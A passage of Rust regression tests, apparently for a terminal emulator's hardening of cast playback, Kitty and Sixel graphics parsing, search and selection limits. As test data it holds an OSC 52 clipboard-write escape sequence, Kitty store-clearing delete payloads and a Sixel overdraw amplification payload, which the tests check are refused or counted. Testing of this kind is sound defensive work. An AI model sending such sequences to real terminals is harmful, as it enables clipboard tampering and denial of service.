        let plan = PlaybackPlan::build(&events, PlaybackPolicy::default());
        assert!(plan.truncated, "aggregate cap not signalled");
        let retained: usize = plan.events().iter().map(|e| e.data.len()).sum();
        assert!(retained <= 32 * 1024 * 1024, "retained {retained} bytes");
    }

    #[test]
    fn proof17_cast_audit_counts_dropped_events() {
        use crate::cast_playback::{PlaybackPlan, PlaybackPolicy, MAX_DURATION_MS};
        use crate::recording::EventKind;
        // Oversized and over-duration events were dropped
        // before the safety audit, so exactly the hostile
        // events were undercounted.
        let events = vec![
            cast_event(0, EventKind::Input, "x".repeat(2 * 1024 * 1024)),
            cast_event(
                MAX_DURATION_MS + 1,
                EventKind::Output,
                "\u{1b}]52;c;SGVsbG8=\u{7}".into(),
            ),
        ];
        let plan = PlaybackPlan::build(&events, PlaybackPolicy::default());
        assert_eq!(plan.audit.input_events, 1);
        assert_eq!(plan.audit.input_bytes, 2 * 1024 * 1024);
        assert_eq!(plan.audit.osc52_payloads, 1);
        // Markers past the chapter cap dropped silently.
        let markers: Vec<_> = (0..1025u64)
            .map(|i| cast_event(i, EventKind::Marker, "m".into()))
            .collect();
        let plan = PlaybackPlan::build(&markers, PlaybackPolicy::default());
        assert_eq!(plan.chapters().len(), 1024);
        assert!(plan.truncated, "chapter cap not signalled");
    }

    #[test]
    fn proof17_cast_summary_recomputes_forged_fields() {
        use crate::cast_playback::{summary, PlaybackPlan, PlaybackPolicy};
        use crate::recording::EventKind;
        // Pub audit/duration fields were trusted by summary:
        // a forged plan could zero the audit or invent a
        // duration.
        let events = vec![cast_event(100, EventKind::Output, "hi".into())];
        let mut plan = PlaybackPlan::build(&events, PlaybackPolicy::default());
        plan.audit.input_events = 999;
        plan.audit.osc52_payloads = 999;
        plan.duration_ms = 999_999;
        plan.playback_duration_ms = 999_999;
        let text = summary(&plan);
        assert!(
            !text.contains("999"),
            "summary trusts forged fields: {text}"
        );
        assert!(text.contains("duration=100ms"), "summary: {text}");
    }

    #[test]
    fn proof17_kitty_delete_spec_requires_delete_action() {
        use crate::graphics::{parse_kitty, ImageStore};
        // `d=` parsed on any action and ImageStore::delete
        // never checked the action: a transmit carrying
        // d=A cleared the whole store.
        for payload in [
            &b"Ga=T,s=1,v=1,d=A;AAAAAA=="[..],
            b"Ga=q,d=a",
            b"Ga=p,i=3,d=a",
        ] {
            assert!(parse_kitty(payload).is_err(), "{payload:?} parsed");
        }
        let mut store = ImageStore::new(1024 * 1024);
        store.insert(Some(3), 1, 1, 1, 1, 0, "kitty").unwrap();
        let mut forged = parse_kitty(b"Ga=d,d=a").unwrap();
        forged.action = crate::graphics::KittyAction::Transmit;
        assert_eq!(store.delete(&forged), 0);
        assert_eq!(store.len(), 1);
    }

    #[test]
    fn proof17_kitty_delete_operands_required() {
        use crate::graphics::parse_kitty;
        // Missing operands, unknown specs, payloads on
        // non-transmission actions, zero ids and a lying S=
        // all parsed as ready commands.
        for payload in [
            &b"Ga=d,d=i"[..],
            b"Ga=d,d=n",
            b"Ga=d,d=p,i=3",
            b"Ga=d,d=q",
            b"Ga=d,d=r",
            b"Ga=d,d=x",
            b"Ga=d,d=y",
            b"Ga=d,d=f",
            b"Ga=d,d=w",
            b"Ga=d,d=a;AAAA",
            b"Ga=p,i=3;AAAA",
            b"Ga=p",
            b"Ga=f",
            b"Ga=T,s=1,v=1,i=0;AAAAAA==",
            b"Ga=T,s=1,v=1,S=99;AAAAAA==",
        ] {
            assert!(parse_kitty(payload).is_err(), "{payload:?} parsed");
        }
        for payload in [
            &b"Ga=d,d=I,i=3"[..],
            b"Ga=d,d=a",
            b"Ga=d,d=z,z=-1",
            b"Ga=d,d=q,x=1,y=2",
            b"Ga=p,i=3,p=1",
        ] {
            assert!(parse_kitty(payload).is_ok(), "{payload:?} refused");
        }
    }

    #[test]
    fn proof17_sixel_repeat_overdraw_refused() {
        use crate::graphics::parse_sixel;
        // `!8192~$` repeated: width checks pass each time
        // (x resets), but data_columns amplifies ~1000x past
        // the canvas a renderer would replay.
        let mut payload = b"0;0;0q".to_vec();
        for _ in 0..20_000 {
            payload.extend_from_slice(b"!8192~$");
        }
        assert!(parse_sixel(&payload).is_err());
        assert!(parse_sixel(b"0;0;0q!8192~").is_ok());
    }

    #[test]
    fn proof17_search_examined_budget_and_truncation() {
        use crate::search::{find_matches, find_matches_reported, SearchOptions};
        // Caps multiplied (200k lines x 100k chars) with no
        // aggregate examined budget, and every truncation
        // (match cap, line cap, query cap) was silent.
        // (Seeded assertion rewritten with the fix to use
        // the report API; the checkpoint asserted the
        // aggregate bound through the legacy API.)
        let mut lines: Vec<String> = (0..200).map(|_| "x".repeat(100_000)).collect();
        lines.push(format!("{}needle", "x".repeat(99_994)));
        let matches = find_matches(&lines, "needle");
        assert!(
            matches.is_empty(),
            "search examined past the aggregate budget: {matches:?}"
        );
        let report = find_matches_reported(&lines, "needle", SearchOptions::default()).unwrap();
        assert!(report.truncated && report.examined_truncated);
        assert!(report.lines_dropped > 0);
        // Match cap, line cap and query cap each signal.
        let report =
            find_matches_reported(&["a".repeat(100_001)], "a", SearchOptions::default()).unwrap();
        assert!(report.match_cap_hit && report.truncated);
        let report = find_matches_reported(
            &[format!("{}needle", "x".repeat(100_000))],
            "needle",
            SearchOptions::default(),
        )
        .unwrap();
        assert_eq!(report.lines_truncated, 1);
        assert!(report.truncated);
        let report = find_matches_reported(
            &["hello".to_string()],
            &"q".repeat(4097),
            SearchOptions::default(),
        )
        .unwrap();
        assert!(report.query_too_long && report.truncated);
    }

    #[test]
    fn proof17_search_match_density_capped() {
        use crate::search::{match_density, SearchMatch};
        // A forged matches slice was collected and sorted
        // whole, unlike highlight_spans' examined cap.
        let matches: Vec<SearchMatch> = (0..150_000)
            .map(|line| SearchMatch {
                line,
                col: 0,
                len: 1,
            })
            .collect();
        let density = match_density(&matches);
        let total: usize = density.iter().map(|(_, n)| n).sum();
        assert!(total <= 100_000, "density examined {total} matches");
    }

    #[test]
    fn proof17_selection_extract_examined_budget() {
        use crate::selection::{CellPos, PaneId, Selection};
        // A click (anchor == head) extracted the cell under
        // it despite is_empty documenting "selects nothing".
        let click = Selection::start(PaneId::Primary, CellPos::new(0, 1));
        assert!(click.is_empty());
        assert_eq!(click.extract(&["abc".to_string()]), "");
        assert_eq!(click.cols_on_line(0, 3), None);
        // Rows of spaces collect+trim 16k chars each; the
        // byte cap only saw the post-trim row, so examined
        // work was unbounded and truncated stayed false.
        let mut sel = Selection::start(PaneId::Primary, CellPos::new(0, 0));
        sel.extend_to(CellPos::new(99_999, 16_383));
        let lines: Vec<String> = (0..1100).map(|_| " ".repeat(16_384)).collect();
        let (text, truncated) = sel.extract_capped(&lines);
        assert!(truncated, "examined budget not signalled");
        assert!(text.len() <= 16 * 1024 * 1024);
    }
}
